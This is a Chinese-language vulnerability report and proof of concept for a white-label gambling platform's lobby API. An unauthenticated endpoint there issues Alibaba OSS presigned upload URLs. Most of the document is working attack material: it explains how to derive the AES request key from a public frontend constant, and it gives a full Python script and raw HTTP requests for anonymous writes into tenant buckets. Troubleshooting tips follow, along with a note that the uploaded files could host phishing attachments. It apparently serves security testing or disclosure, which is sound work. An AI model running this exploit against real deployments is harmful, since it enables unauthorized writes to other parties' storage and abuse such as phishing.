# 白标博彩 SaaS 大厅 /hall/api/finance/upload/presigned/urls —— 匿名签发 OSS 预签名 PUT 凭据

## 0. 前置条件
- 入口：`POST https://<lobby-host>/hall/api/finance/upload/presigned/urls`（玩家侧 API 网关，常为 `<N>.<brand>.com` 这类数字子域）
- **无需账号、无需 Cookie、无需 token/Token/sign**，只要两个头：`siteCode: <租户号>`、`x-data-mode: json_cipher`
- 请求体走前端公开协议：AES-128-CBC，ZeroPadding，base64 后塞进 `{"encryptString":"..."}`
  - key = `md5(STATIC_TOKEN + md5(STATIC_TOKEN))[2:18]`（md5 十六进制串取第 2~17 位，16 字符）
  - IV = `5421698523412578`
  - `STATIC_TOKEN` 不是用户凭据，是前端 bundle 里的公开常量：`curl -s https://<lobby-host>/assets/ | grep` 或直接抓 `commonChunk.*.js` / `chunk-closure-startup.*.js`，grep `staticToken|deviceFingerprint` 附近常量
- 响应同为密文：`{"encryptString":"..."}`，用同一 key、但按 PKCS7 去填充解（请求 ZeroPadding / 响应 PKCS7）
- `siteCode` 可从 `/cocos/config_data.json`（key=`thanks,pig4cloud`，AES-128-ECB/PKCS7）或 `GET /` 的 bundle 里取

## 1. 一条龙脚本
```python
#!/usr/bin/env python3
# pip install pycryptodome requests
import base64, hashlib, json, sys, requests
from Crypto.Cipher import AES

BASE        = sys.argv[1] if len(sys.argv) > 1 else "https://<lobby-host>"
SITE_CODE   = "<siteCode>"        # 例: 2636
STATIC_TOKEN= "<staticToken>"     # 前端 bundle 公开常量
IV          = b"5421698523412578"
H = {"siteCode": SITE_CODE, "x-data-mode": "json_cipher",
     "Content-Type": "application/json"}

def key():
    t = STATIC_TOKEN
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def pad0(b):
    return b + b"\x00" * (-len(b) % 16)

def enc(obj):
    c = AES.new(key(), AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad0(json.dumps(obj, separators=(",", ":")).encode()))).decode()

def dec(s):
    c = AES.new(key(), AES.MODE_CBC, IV)
    raw = c.decrypt(base64.b64decode(s))
    return raw.rstrip(b"\x00")          # ZeroPadding 兜底，PKCS7 则用 unpad

content = b"presign-write-probe-" + b"A" * 41
md5_b64 = base64.b64encode(hashlib.md5(content).digest()).decode()   # 必须 base64，不能 hex

body = {"deviceFingerprint": "", "fileInfos": [{
    "fileName": "zz.txt", "fileSize": len(content),
    "fileType": "image/jpeg", "fileMD5": md5_b64}]}

r = requests.post(BASE + "/hall/api/finance/upload/presigned/urls",
                  headers=H, json={"encryptString": enc(body)}, timeout=20)
print(r.status_code, r.text[:200])
d = json.loads(dec(r.json()["encryptString"]))
print(json.dumps(d, ensure_ascii=False, indent=2))
item = d["data"][0]

# 2) 按服务端返回的 path + headers 原样 PUT（不要自己改 Content-MD5 / ACL 头）
host = "<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com"
pr = requests.put("https://" + host + item["path"], data=content, headers=item["headers"], timeout=20)
print("PUT", pr.status_code, pr.headers.get("ETag"))

# 3) 二次 PUT 应为 409 FileAlreadyExists（证明第一次真的落盘）
pr2 = requests.put("https://" + host + item["path"], data=content, headers=item["headers"], timeout=20)
print("PUT2", pr2.status_code, pr2.text[:200])

# 4) 匿名 GET 应为 403 AccessDenied（对象 private，不可回读）
gr = requests.get("https://" + host + item["path"].split("?")[0], timeout=20)
print("GET", gr.status_code, gr.text[:200])
```

## 2. 纯 HTTP 版本（不写脚本时照抄）
```
POST /hall/api/finance/upload/presigned/urls HTTP/1.1
Host: <lobby-host>
siteCode: <siteCode>
x-data-mode: json_cipher
Content-Type: application/json

{"encryptString":"<AES-128-CBC(ZeroPadding, base64) of {\"deviceFingerprint\":\"\",\"fileInfos\":[{\"fileName\":\"zz.txt\",\"fileSize\":41,\"fileType\":\"image/jpeg\",\"fileMD5\":\"<base64(md5(content))>\"}]}>"}

--> 200 {"encryptString":"..."} 解密:
{"code":1,"msg":"返回成功","data":[{
  "objectKey":"external-upload/finance/upload/user-<uid>/<hash>.jpg",
  "path":"/external-upload/finance/upload/user-<uid>/<hash>.jpg?x-oss-credential=<REDACTED_AK>%2F20261111%2Fap-southeast-1%2Foss%2Faliyun_v4_request&x-oss-date=...&x-oss-expires=3600&x-oss-signature=<REDACTED_SIG>",
  "headers":{"Content-MD5":"<base64(md5)>","Content-Type":"image/jpeg",
             "x-oss-forbid-overwrite":"true","x-oss-object-acl":"private"}}]}

PUT /external-upload/finance/upload/user-<uid>/<hash>.jpg?x-oss-credential=...&x-oss-signature=... HTTP/1.1
Host: <bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com
Content-Type: image/jpeg
Content-MD5: <base64(md5(content))>
x-oss-object-acl: private
x-oss-forbid-overwrite: true

<arbitrary bytes>            --> 200（空响应体）
二次同包                    --> 409 <Code>FileAlreadyExists</Code>
匿名 GET 同路径              --> 403 <Code>AccessDenied</Code>
```

## 3. 判据（缺一不可，避免过度结论）
| 步骤 | 成立现象 | 说明 |
|---|---|---|
| 匿名签发 | 200 且 code=1，data[0].path 含 `x-oss-signature` / `x-oss-credential` | 核心越权点：无 token 也签发 |
| 匿名写 | PUT 200（或 204），ETag 存在 | 写入生效 |
| 落盘反证 | 同 URL 二次 PUT → 409 FileAlreadyExists | 非 CDN/网关假成功 |
| 读边界 | 匿名 GET 对象 → 403 AccessDenied | 对象 private：可写不可读，**不要**写成"私有桶被公开" |
| 阴性对照 | 伪造随机 token → 410099「当前设备已被登出」 | 证明不是"任何 token 都放行"，而是"不带 token 走匿名分支" |

## 4. 失败时的常见原因
- `InvalidDigest`：`fileMD5` / `Content-MD5` 传成了 hex。必须是 `base64(md5(content))`（后端会把 fileMD5 原值直接当 Content-MD5 用）。改了内容就要同步改 MD5，否则 PUT 报 digest 不匹配。
- 请求体解不出 / 400：`STATIC_TOKEN` 取错或不是本租户的 bundle；key 切片必须是 md5 十六进制串的 `[2:18]`，不是 `[0:16]`；请求 ZeroPadding、响应 PKCS7 不能混。
- `siteCode` 不对 → 无租户/其它错误码：从 `/cocos/config_data.json` 或 bundle 里取，别猜。
- PUT 403 `AccessDenied because of bucket acl`：没带服务端返回的 `x-oss-object-acl: private` 之外的自造头，或 URL 过期（`x-oss-expires` 3600s）。签名 URL 只有 ~1 小时寿命，重新签发即可。
- PUT 404：path 必须整段原样拼到 `https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com` 后面（path 自带前导 `/external-upload/...`），不要自己拼 `external-upload/`。
- 想回读验证：对象 private，匿名 GET 必然 403 —— 用二次 PUT 的 409 来证明落盘，不要靠回读。
- 影响边界：服务端固定 `external-upload/finance/upload/user-<uid>/<hash>.<ext>` 前缀与后缀，不能指定路径、不能改扩展名为 .html 注入站点；可作为钓鱼附件投递位/占位或被业务后端再次引用的素材位，属 medium。